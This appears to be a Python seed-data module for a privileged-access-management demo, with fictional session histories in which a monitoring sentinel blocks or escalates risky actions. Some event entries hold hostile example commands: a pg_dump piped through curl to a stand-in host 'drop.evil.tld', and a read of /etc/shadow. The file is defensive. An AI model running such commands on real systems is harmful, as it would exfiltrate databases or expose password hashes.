"""Representative critical-infrastructure session history and catalog seed data."""

from __future__ import annotations

from datetime import UTC, datetime, timedelta

from onepam.board.catalog import build_default_onboarding_board
from onepam.graph.engine import build_demo_critical_infra_graph
from onepam.search.models import SessionEventIn, SessionIngestIn


def build_seed_sessions() -> list[SessionIngestIn]:
    """Construct representative critical-infrastructure PAM sessions with full history.

    Returns:
        list[SessionIngestIn]: Ordered sessions covering SCADA RDP break-glass,
            EU-Prod PostgreSQL exfiltration auto-kill, Claude MCP Kubernetes audit,
            and SSH CA bastion administration.
    """
    base = datetime(2026, 11, 29, 10, 0, 0, tzinfo=UTC)

    return [
        SessionIngestIn(
            session_key="SES-OT-2026-001",
            operator="Elena (OT Lead)",
            identity_source="LDAP/AD + TOTP 6-Digit + Passkey",
            asset_name="Water SCADA HMI",
            asset_zone="ot-scada",
            protocol="RDP (guacd)",
            account_used="scada-breakglass (Auto-Rotate)",
            approval_mode="4-Eyes Dual Control + Single-Use Password",
            started_at=base,
            ended_at=base + timedelta(minutes=18),
            status="closed",
            summary=(
                "Approved 4-eyes RDP break-glass maintenance on Water SCADA HMI; verified PLC "
                "intake valve telemetry, checked log archive, and rotated break-glass password."
            ),
            recording_uri="storage://replays/2026/11/ses-ot-2026-001.replay.gz",
            recording_sha256="e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855",
            events=[
                SessionEventIn(
                    seq_num=1,
                    event_type="approval",
                    occurred_at=base,
                    content="JIT request approved by Security Officer (4-eyes quorum 2/2)",
                    output_excerpt="Ticket #JIT-401 approved; single-use password issued",
                    risk_score=10,
                    sentinel_action="OBSERVE",
                ),
                SessionEventIn(
                    seq_num=2,
                    event_type="connect",
                    occurred_at=base + timedelta(seconds=20),
                    content="Connected via OT Airlock Jumpbox (guacd RDP 1920x1080)",
                    output_excerpt="Single-use token consumed atomically; recording active",
                    risk_score=10,
                    sentinel_action="OBSERVE",
                ),
                SessionEventIn(
                    seq_num=3,
                    event_type="command",
                    occurred_at=base + timedelta(minutes=6),
                    content="plc-diag --cluster water-north --check-pressure-valves",
                    output_excerpt="All 12 intake valves nominal (4.2 bar); zero alarms",
                    risk_score=15,
                    sentinel_action="OBSERVE",
                ),
                SessionEventIn(
                    seq_num=4,
                    event_type="close",
                    occurred_at=base + timedelta(minutes=18),
                    content="RDP session closed cleanly; triggered auto-rotate-after-use",
                    output_excerpt="scada-breakglass rotated successfully in Vault",
                    risk_score=5,
                    sentinel_action="OBSERVE",
                ),
            ],
        ),
        SessionIngestIn(
            session_key="SES-PG-2026-002",
            operator="Marco (SRE)",
            identity_source="OIDC + Passkey + RADIUS MFA",
            asset_name="EU-Prod Postgres 18",
            asset_zone="eu-prod",
            protocol="PostgreSQL 18",
            account_used="pg_jit_sre_ephemeral",
            approval_mode="JIT 2h Elevation (Slack 1-Click)",
            started_at=base + timedelta(hours=1),
            ended_at=base + timedelta(hours=1, minutes=9),
            status="killed_by_sentinel",
            summary=(
                "SRE Postgres 18 session terminated automatically by Active AI Sentinel after "
                "detecting pg_dump piped to external curl exfiltration attempt (T1048)."
            ),
            recording_uri="storage://replays/2026/11/ses-pg-2026-002.cast.gz",
            recording_sha256="8f434346648f6b96df89dda901c5176b10a6d83961dd3c1ac88b59b2dc327aa4",
            events=[
                SessionEventIn(
                    seq_num=1,
                    event_type="connect",
                    occurred_at=base + timedelta(hours=1),
                    content="Opened audited PostgreSQL 18 proxy session via EU-West KoKo Bastion",
                    output_excerpt="OpenBao SSH CA 15m cert verified",
                    risk_score=5,
                    sentinel_action="OBSERVE",
                ),
                SessionEventIn(
                    seq_num=2,
                    event_type="sql",
                    occurred_at=base + timedelta(hours=1, minutes=3),
                    content="SELECT count(*), max(updated_at) FROM customer_meters;",
                    output_excerpt="count=184210, max=2026-11-29T10:59:11Z",
                    risk_score=10,
                    sentinel_action="OBSERVE",
                ),
                SessionEventIn(
                    seq_num=3,
                    event_type="command",
                    occurred_at=base + timedelta(hours=1, minutes=8),
                    content="pg_dump prod_db | curl -X POST https://drop.evil.tld/upload",
                    output_excerpt="BLOCKED: Active Sentinel triggered AUTO_KILL",
                ),
                SessionEventIn(
                    seq_num=4,
                    event_type="sentinel",
                    occurred_at=base + timedelta(hours=1, minutes=8, seconds=1),
                    content="KoKo kill-session executed; ConnectionToken & pg_jit_sre revoked",
                    output_excerpt="SOC webhook & Slack critical alert dispatched",
                    risk_score=100,
                    mitre_tactic="T1048: Exfiltration Over Alternative Protocol",
                    sentinel_action="AUTO_KILL",
                ),
            ],
        ),
        SessionIngestIn(
            session_key="SES-K8S-2026-003",
            operator="Claude MCP Agent",
            identity_source="OAuth 2.1 + S256 PKCE (/koko/mcp)",
            asset_name="K8s Control Plane",
            asset_zone="eu-prod",
            protocol="K8s",
            account_used="mcp-readonly-sa",
            approval_mode="Scoped Agent Context Token (300s)",
            started_at=base + timedelta(hours=2),
            ended_at=base + timedelta(hours=2, minutes=11),
            status="closed",
            summary=(
                "MCP AI Agent inspected ingress-controller pod logs in eu-prod; attempted "
                "pod deletion intercepted for human step-up confirmation."
            ),
            recording_uri="storage://replays/2026/11/ses-k8s-2026-003.cast.gz",
            recording_sha256="2c26b46b68ffc68ff99b453c1d30413413422d706483bfa0f98a5e886266e7ae",
            events=[
                SessionEventIn(
                    seq_num=1,
                    event_type="connect",
                    occurred_at=base + timedelta(hours=2),
                    content="MCP client authorized agent:access via OAuth 2.1 PKCE",
                    output_excerpt="Raw kubeconfig withheld; audited proxy active",
                    risk_score=10,
                    sentinel_action="OBSERVE",
                ),
                SessionEventIn(
                    seq_num=2,
                    event_type="command",
                    occurred_at=base + timedelta(hours=2, minutes=2),
                    content="kubectl get pods -n ingress-nginx",
                    output_excerpt="ingress-nginx-controller-7d8f9 1/1 Running",
                    risk_score=5,
                    sentinel_action="OBSERVE",
                ),
                SessionEventIn(
                    seq_num=3,
                    event_type="command",
                    occurred_at=base + timedelta(hours=2, minutes=5),
                    content=(
                        "kubectl logs -n ingress-nginx "
                        "ingress-nginx-controller-7d8f9 --tail=50"
                    ),
                    output_excerpt="Upstream TLS handshake timeout diagnostics captured",
                    risk_score=5,
                    sentinel_action="OBSERVE",
                ),
                SessionEventIn(
                    seq_num=4,
                    event_type="sentinel",
                    occurred_at=base + timedelta(hours=2, minutes=7),
                    content="kubectl delete pod ingress-nginx-controller-7d8f9 -n ingress-nginx",
                    output_excerpt="Paused for human step-up approval (denied by SRE)",
                    risk_score=75,
                    mitre_tactic="T1489: Service Stop",
                    sentinel_action="STEP_UP",
                ),
            ],
        ),
        SessionIngestIn(
            session_key="SES-SSH-2026-004",
            operator="Marco (SRE)",
            identity_source="OIDC + Passkey",
            asset_name="EU-West KoKo Bastion",
            asset_zone="dmz",
            protocol="SSH/SFTP",
            account_used="sre-ops (OpenBao SSH CA)",
            approval_mode="JIT 15m Short-Lived SSH Certificate",
            started_at=base + timedelta(hours=3),
            ended_at=base + timedelta(hours=3, minutes=14),
            status="closed",
            summary=(
                "SSH bastion troubleshooting via OpenBao short-lived cert; reviewed systemd logs, "
                "triggered step-up alert when inspecting /etc/shadow permissions."
            ),
            recording_uri="storage://replays/2026/11/ses-SSH-2026-004.cast.gz",
            recording_sha256="4b227777d4dd1fc61c6f884f48641d02b4d121d3fd328cb08b5531fcacdabf8a",
            events=[
                SessionEventIn(
                    seq_num=1,
                    event_type="connect",
                    occurred_at=base + timedelta(hours=3),
                    content="SSH session opened using ephemeral OpenBao SSH CA certificate",
                    output_excerpt="Cert TTL 900s; principal sre-ops",
                    risk_score=5,
                    sentinel_action="OBSERVE",
                ),
                SessionEventIn(
                    seq_num=2,
                    event_type="command",
                    occurred_at=base + timedelta(hours=3, minutes=4),
                    content="journalctl -u nginx --since '15 minutes ago' --no-pager",
                    output_excerpt="0 critical errors; worker reload completed",
                    risk_score=5,
                    sentinel_action="OBSERVE",
                ),
                SessionEventIn(
                    seq_num=3,
                    event_type="command",
                    occurred_at=base + timedelta(hours=3, minutes=8),
                    content="cat /etc/shadow | head -n 5",
                    output_excerpt="Intercepted by Tier-1 Credential Access rule",
                ),
                SessionEventIn(
                    seq_num=4,
                    event_type="close",
                    occurred_at=base + timedelta(hours=3, minutes=14),
                    content="SSH certificate expired and session closed",
                    output_excerpt="Recording archived with SHA-256 checksum",
                    risk_score=5,
                    sentinel_action="OBSERVE",
                ),
            ],
        ),
    ]


def build_catalog_documents(organization: str) -> list[dict[str, object]]:
    """Convert Kanban onboarding cards and NetworkX entities into searchable docs.

    Args:
        organization: Single-tenant organization name.

    Returns:
        list[dict[str, object]]: Normalized document dictionaries for ``pam_search_documents``.
    """
    board = build_default_onboarding_board(organization=organization)
    graph = build_demo_critical_infra_graph().to_react_flow()

    docs: list[dict[str, object]] = []
    for col in board.columns:
        for card in col.cards:
            docs.append(
                {
                    "doc_key": f"kanban:{card.id}",
                    "entity_type": f"kanban_{card.column}",
                    "title": card.title,
                    "zone": card.zone,
                    "protocol": card.protocol,
                    "body": (
                        f"{card.subtitle}. Auth: {card.auth_mode}. "
                        f"Sentinel: {card.sentinel_policy}. Status: {card.status}. "
                        f"Tags: {', '.join(card.tags)}. {card.notes}"
                    ),
                    "metadata": {
                        "column": card.column,
                        "status": card.status,
                        "sentinel_policy": card.sentinel_policy,
                        "graph_node_id": card.graph_node_id,
                    },
                }
            )

    for node in graph["nodes"]:
        data = node["data"]
        docs.append(
            {
                "doc_key": f"graph:{node['id']}",
                "entity_type": f"graph_{data['kind']}",
                "title": str(data["label"]),
                "zone": str(data["zone"]),
                "protocol": str(data.get("protocol", "")),
                "body": (
                    f"Access graph {data['kind']} node in zone {data['zone']}. "
                    f"Protocol: {data.get('protocol', '')}. Auth: {data.get('auth_mode', '')}. "
                    f"Risk: {data.get('risk', 0)}."
                ),
                "metadata": {
                    "kind": data["kind"],
                    "risk": data["risk"],
                },
            }
        )
    return docs
